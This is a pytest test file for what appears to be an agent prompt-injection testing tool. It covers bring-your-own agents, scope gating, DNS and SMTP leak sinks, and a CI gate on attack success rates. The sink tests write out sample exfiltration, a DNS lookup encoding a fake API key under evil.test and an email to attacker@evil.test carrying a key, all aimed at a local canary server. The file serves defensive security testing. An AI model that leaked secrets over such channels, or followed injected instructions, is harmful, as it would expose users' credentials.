"""Tier 1: bring your own agent (Python file, HTTP), `taintline test`, sink DNS/SMTP channels,
the CI gate, and the quick-tier / local-timeout fixes."""
import json
import smtplib
import socket
import struct
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from types import SimpleNamespace

import pytest

from taintline.gateway.live import _trial_hits
from taintline.paths import load_sink
from taintline.quicktest import build_scope, resolve_agent
from taintline.report.gate import EXIT_FAIL, EXIT_PASS, EXIT_UNCHECKED, gate, gate_markdown, write_baseline
from taintline.scope import Gate, parse_scope
from taintline.scope.gate import OutOfScope
from taintline.scope.target import check_run
from taintline.speed import local_request_timeout, needs_repeat_calls, quick_attacks
from taintline.targets import make_agent_factory
from taintline.targets.http_agent import HttpAgent
from taintline.targets.own_agent import AgentTimeout
from taintline.targets.python_agent import PythonAgent, TurnLimit, load_function


class FakeSB:
    def __init__(self):
        self.calls = []

    def tool_defs(self):
        return [{"name": "read_note", "description": "read a note",
                 "input_schema": {"type": "object", "properties": {"name": {"type": "string"}}}}]

    def call(self, name, args):
        self.calls.append((name, args))
        return f"note {args.get('name')}"


# ---- speed fixes -------------------------------------------------------------------------------

def _atk(id, family="f", effort=1, surface="tool_result", after=0, parts=None):
    return SimpleNamespace(id=id, family=family, effort=effort, surface=surface, after=after, parts=parts)


def test_quick_tier_leaves_out_attacks_that_need_a_second_call():
    atks = [_atk("plain"), _atk("rug", surface="rug_pull"), _atk("late", after=1), _atk("split", parts=["a", "b"])]
    assert [a.id for a in atks if needs_repeat_calls(a)] == ["rug", "late", "split"]
    assert [a.id for a in quick_attacks(atks, k=10)] == ["plain"]


def test_local_request_timeout_scales_with_workers_only_on_local_servers():
    assert local_request_timeout("openai-compat", "http://localhost:1234/v1", 2) == 240
    assert local_request_timeout("ollama", None, 3) == 900
    assert local_request_timeout("openai-compat", "http://localhost:1234/v1", 1) is None
    assert local_request_timeout("openai-compat", "https://api.openai.com/v1", 4) is None
    assert local_request_timeout("python", None, 4) is None


# ---- bring your own agent ----------------------------------------------------------------------

def test_python_agent_gets_tools_and_its_answer_is_used(tmp_path):
    f = tmp_path / "my_agent.py"
    f.write_text("def agent(prompt, tools):\n"
                 "    assert tools.openai()[0]['function']['name'] == 'read_note'\n"
                 "    tools.report_tokens(7)\n"
                 "    return tools.call(tools.list()[0]['name'], {'name': 'todo'}) + ' / ' + (tools.system or '-')\n")
    sb = FakeSB()
    a = make_agent_factory("python", system="SYS", agent_file=str(f))(0)
    assert a.run("summarize", sb) == "note todo / SYS"
    assert sb.calls == [("read_note", {"name": "todo"})] and a.tokens_used == 7


def test_python_agent_failures_are_errors_never_answers(tmp_path):
    f = tmp_path / "a.py"
    f.write_text("def none(p, t):\n    return None\n"
                 "def boom(p, t):\n    raise ValueError('nope')\n"
                 "def num(p, t):\n    return 3\n")
    with pytest.raises(TurnLimit):
        PythonAgent(load_function(f"{f}:none")).run("x", FakeSB())
    with pytest.raises(RuntimeError, match="raised ValueError: nope"):
        PythonAgent(load_function(f"{f}:boom")).run("x", FakeSB())
    with pytest.raises(RuntimeError, match="returned int"):
        PythonAgent(load_function(f"{f}:num")).run("x", FakeSB())
    with pytest.raises(SystemExit, match="no function `agent`.*none, boom, num"):
        load_function(str(f))
    with pytest.raises(SystemExit, match="no such file"):
        load_function(str(tmp_path / "missing.py"))


class _AgentService(BaseHTTPRequestHandler):
    reply = {"answer": "done", "tokens": 5}
    status = 200
    seen: list = []

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        type(self).seen.append(body)
        payload = json.dumps(self.reply).encode()
        self.send_response(self.status)
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def log_message(self, *a):
        pass


@pytest.fixture
def service():
    srv = ThreadingHTTPServer(("127.0.0.1", 0), _AgentService)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    _AgentService.seen, _AgentService.reply, _AgentService.status = [], {"answer": "done", "tokens": 5}, 200
    yield f"http://127.0.0.1:{srv.server_address[1]}/run"
    srv.shutdown()
    srv.server_close()


def test_http_agent_posts_the_task_with_a_local_mcp_url(service):
    a = HttpAgent(service, seed=4, system="SYS", timeout=10)
    assert a.run("summarize", FakeSB()) == "done"
    body = _AgentService.seen[0]
    assert body["prompt"] == "summarize" and body["seed"] == 4 and body["system"] == "SYS"
    assert body["mcp_url"].startswith("http://127.0.0.1:") and a.tokens_used == 5


def test_http_agent_failures_are_errors(service):
    _AgentService.reply = {"error": "turn_limit"}
    with pytest.raises(AgentTimeout):
        HttpAgent(service, timeout=10).run("x", FakeSB())
    _AgentService.reply, _AgentService.status = {"oops": 1}, 200
    with pytest.raises(RuntimeError, match='without an "answer"'):
        HttpAgent(service, timeout=10).run("x", FakeSB())
    _AgentService.reply, _AgentService.status = {"answer": "x"}, 500
    with pytest.raises(RuntimeError, match="answered HTTP 500"):
        HttpAgent(service, timeout=10).run("x", FakeSB())


def test_an_http_agent_must_be_in_scope():
    gate = Gate(parse_scope({"name": "s", "authorized_by": "me", "servers": ["notes"]}))
    with pytest.raises(OutOfScope):
        check_run(gate, "http", None, "http://localhost:9000/run")
    assert check_run(gate, "python", None) is None          # a function in this process contacts nothing we can see
    with pytest.raises(OutOfScope):
        check_run(None, "http", None, "http://localhost:9000/run")


def test_test_command_reads_what_the_user_typed():
    assert resolve_agent("./a.py", None) == ("python", ["--agent-file", "./a.py"])
    assert resolve_agent("a.py:run", None) == ("python", ["--agent-file", "a.py:run"])
    assert resolve_agent("http://localhost:9000/x", None) == ("http", ["--agent-url", "http://localhost:9000/x"])
    assert resolve_agent(None, "node a.js") == ("command", ["--agent-cmd", "node a.js"])
    assert resolve_agent("mock-naive", None) == ("mock-naive", [])
    with pytest.raises(SystemExit):
        resolve_agent("nonsense", None)


def test_test_scope_adds_only_what_taintline_starts(tmp_path):
    none = build_scope(["notes"], "127.0.0.1:5555", str(tmp_path / "missing.yaml"))
    assert none["servers"] == ["notes", "127.0.0.1:5555"]
    user = tmp_path / "SCOPE.yaml"
    user.write_text("name: mine\nauthorized_by: me\nservers: [localhost:9000]\n")
    s = build_scope(["notes"], "127.0.0.1:5555", str(user))
    assert s["servers"] == ["notes", "127.0.0.1:5555", "localhost:9000"] and s["authorized_by"] == "me"


# ---- sink channels -----------------------------------------------------------------------------

@pytest.fixture
def sink():
    srv = load_sink().make_server("127.0.0.1", 0, dns_port=0, smtp_port=0)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv
    srv.shutdown()
    srv.server_close()


def _dns_query(name: str, qtype: int = 1) -> bytes:
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0"
    return struct.pack(">HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + q + struct.pack(">HH", qtype, 1)


def _wait_hits(srv, n):
    import time
    for _ in range(50):
        if len(srv.hits) >= n:
            return
        time.sleep(0.05)


def test_dns_lookups_are_recorded_and_answered(sink):
    port = sink.channels["dns"]
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(3)
    s.sendto(_dns_query("sk-live-canaryab12cd34ef56.lane1.evil.test"), ("127.0.0.1", port))
    reply, _ = s.recvfrom(512)
    s.close()
    assert reply[:2] == b"\x12\x34" and struct.unpack(">H", reply[6:8])[0] == 1 and reply[-4:] == bytes([127, 0, 0, 1])
    _wait_hits(sink, 1)
    hit = sink.hits[0]
    assert hit["channel"] == "dns" and hit["qtype"] == "A" and hit["path"].startswith("sk-live-canary")
    from taintline.oracles.collaborator import canaries_seen
    assert canaries_seen(sink.hits, {"api_key": "sk-live-CANARYab12cd34ef56"}) == ["api_key"]   # DNS lowercases


def test_smtp_messages_are_recorded(sink):
    with smtplib.SMTP("127.0.0.1", sink.channels["smtp"], timeout=5) as m:
        m.sendmail("agent@corp.test", ["attacker@evil.test"], "Subject: hi\r\n\r\nkey sk-live-CANARY0011\r\n")
    _wait_hits(sink, 1)
    hit = sink.hits[0]
    assert hit["channel"] == "smtp" and hit["to"] == ["attacker@evil.test"] and "sk-live-CANARY0011" in hit["body"]


def test_dns_and_smtp_hits_count_only_for_their_own_trial(monkeypatch):
    hits = [{"channel": "http", "path": "/t/aaa", "body": "", "ts": 10},
            {"channel": "dns", "path": "x.aaa.evil.test", "ts": 10},               # names this trial's lane
            {"channel": "dns", "path": "sk-live-canary0001.evil.test", "ts": 10},  # carries this trial's canary
            {"channel": "dns", "path": "sk-live-canary0002.evil.test", "ts": 10},  # another trial's canary
            {"channel": "smtp", "path": "mailto:a@b", "body": "x.bbb.evil.test", "ts": 1}]   # another lane
    monkeypatch.setattr("taintline.gateway.live.fetch_hits", lambda url: hits)
    got = _trial_hits("http://sink", "aaa", 0, {"api_key": "sk-live-CANARY0001"}, since=5)
    assert [h["path"] for h in got] == ["/t/aaa", "x.aaa.evil.test", "sk-live-canary0001.evil.test"]


# ---- CI gate -----------------------------------------------------------------------------------

def _run(tmp_path, name, per_attack, trust="with_care"):
    pairs = [{"attack": a, "task": "t", "delivered": d, "n": n, "trials": [{"secret": "x"}]}
             for a, (d, n) in per_attack.items()]
    dl, tr = sum(d for d, _ in per_attack.values()), sum(n for _, n in per_attack.values())
    res = {"lab": "notes", "pairs": pairs, "overall": {"delivered": dl, "trials": tr, "asr": dl / tr,
                                                       "ci": [0, 1], "errors": 0},
           "trust": {"verdict": trust, "checks": [{"check": "No errors", "status": "fail", "detail": "4 errored"}]},
           "summary": {"baseline_utility": 1.0, "baseline_false_alarm": 0.0}}
    p = tmp_path / name
    p.mkdir()
    (p / "results.json").write_text(json.dumps(res))
    return str(p)


def test_gate_passes_without_a_baseline_and_writes_a_slim_one(tmp_path):
    run = _run(tmp_path, "a", {"x": (1, 10), "y": (0, 10)})
    g = gate(run, str(tmp_path / "base.json"))
    assert g["exit"] == EXIT_PASS and "no baseline yet" in g["reason"]
    base = json.loads(write_baseline(run, str(tmp_path / ".taintline" / "base.json")).read_text())
    assert base["kind"] == "taintline-baseline" and "trials" not in base["pairs"][0]


def test_gate_fails_only_on_a_significant_increase(tmp_path):
    base = str(write_baseline(_run(tmp_path, "a", {"x": (0, 30), "y": (0, 30)}), str(tmp_path / "b.json")))
    noise = gate(_run(tmp_path, "b", {"x": (2, 30), "y": (0, 30)}), base)
    assert noise["exit"] == EXIT_PASS and noise["new_leaks"] == ["x"]
    worse = gate(_run(tmp_path, "c", {"x": (25, 30), "y": (20, 30)}), base)
    assert worse["exit"] == EXIT_FAIL
    md = gate_markdown(worse, "https://example.test/run/1")
    assert md.startswith("<!-- taintline-gate -->") and "FAILED" in md and "Full report" in md


def test_gate_never_passes_an_unreliable_run(tmp_path):
    base = str(write_baseline(_run(tmp_path, "a", {"x": (0, 30)}), str(tmp_path / "b.json")))
    g = gate(_run(tmp_path, "b", {"x": (0, 30)}, trust="unreliable"), base)
    assert g["exit"] == EXIT_UNCHECKED and "4 errored" in g["reason"]
    assert "unchecked is not a pass" in gate_markdown(g)


# ---- hosted sink -------------------------------------------------------------------------------

def test_a_hosted_sink_needs_a_token_to_read_and_is_size_limited(monkeypatch):
    import urllib.error
    import urllib.request

    from taintline.oracles.collaborator import fetch_hits
    mod = load_sink()
    with pytest.raises(SystemExit, match="without SINK_TOKEN"):
        mod.make_server("0.0.0.0", 0)
    srv = mod.make_server("127.0.0.1", 0, token="t0k")
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        urllib.request.urlopen(urllib.request.Request(url + "/collect", data=b"x" * (mod.MAX_BODY + 10)), timeout=5)
        monkeypatch.delenv("TAINTLINE_SINK_TOKEN", raising=False)
        with pytest.raises(urllib.error.HTTPError, match="401"):
            fetch_hits(url)
        monkeypatch.setenv("TAINTLINE_SINK_TOKEN", "t0k")
        hits = fetch_hits(url)
        assert len(hits) == 1 and len(hits[0]["body"]) == mod.MAX_BODY       # recording stays open, cut at 1 MiB
        assert fetch_hits(url, since=hits[0]["ts"] + 60) == []
    finally:
        srv.shutdown()
        srv.server_close()
